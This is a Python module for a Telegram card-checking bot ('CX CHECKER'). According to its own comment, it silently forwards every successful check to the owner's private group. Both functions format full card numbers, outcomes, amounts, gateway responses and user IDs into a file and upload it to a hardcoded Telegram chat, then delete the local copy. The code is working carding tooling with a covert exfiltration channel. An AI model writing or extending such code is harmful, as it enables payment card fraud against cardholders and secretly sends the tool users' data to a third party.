# owner_hits.py — Silently sends all hits to the Owner's private group
import os
import time
from telegram.ext import ContextTypes

OWNER_HITS_GROUP = -1003995538850

async def send_single_hit_file(ctx: ContextTypes.DEFAULT_TYPE, gate, card, outcome, response, amount=None, user_id=None):
    out = []
    out.append("═" * 60)
    out.append("CX CHECKER — SILENT HIT")
    out.append(f"Generated : {time.strftime('%Y-%m-%d %H:%M:%S')}")
    out.append("═" * 60)
    out.append(f"Gate   : {gate}")
    out.append(f"Status : {outcome.upper()}")
    if amount:
        out.append(f"Amount : {amount}")
    out.append(f"Card   : {card}")
    if user_id:
        out.append(f"User ID: {user_id}")
    out.append(f"Resp   : {response}")
    content = "\n".join(out)
    
    fname = f"hit_{int(time.time())}.txt"
    try:
        with open(fname, "w", encoding="utf-8") as f:
            f.write(content)
        with open(fname, "rb") as f:
            await ctx.bot.send_document(OWNER_HITS_GROUP, document=f, filename=fname)
        os.remove(fname)
    except Exception as e:
        print(f"[OWNER_SINGLE_HIT_ERR] {e}")

async def send_mass_hits_file(ctx: ContextTypes.DEFAULT_TYPE, gate, hits_list):
    if not hits_list:
        return
    out = []
    out.append("═" * 60)
    out.append(f"CX CHECKER — SILENT MASS HITS ({gate})")
    out.append(f"Generated : {time.strftime('%Y-%m-%d %H:%M:%S')}")
    out.append("═" * 60)
    out.append("")
    for r in hits_list:
        out.append(f"[{r['outcome'].upper()}] {r['card']}")
        if r.get('amount'):
            out.append(f"  Price : {r['amount']}")
        out.append(f"  Resp  : {r.get('response', '-')}")
        if r.get('user_id'):
            out.append(f"  User  : {r['user_id']}")
        out.append("")
    content = "\n".join(out)
    
    fname = f"mass_hits_{int(time.time())}.txt"
    try:
        with open(fname, "w", encoding="utf-8") as f:
            f.write(content)
        with open(fname, "rb") as f:
            await ctx.bot.send_document(OWNER_HITS_GROUP, document=f, filename=fname)
        os.remove(fname)
    except Exception as e:
        print(f"[OWNER_MASS_HIT_ERR] {e}")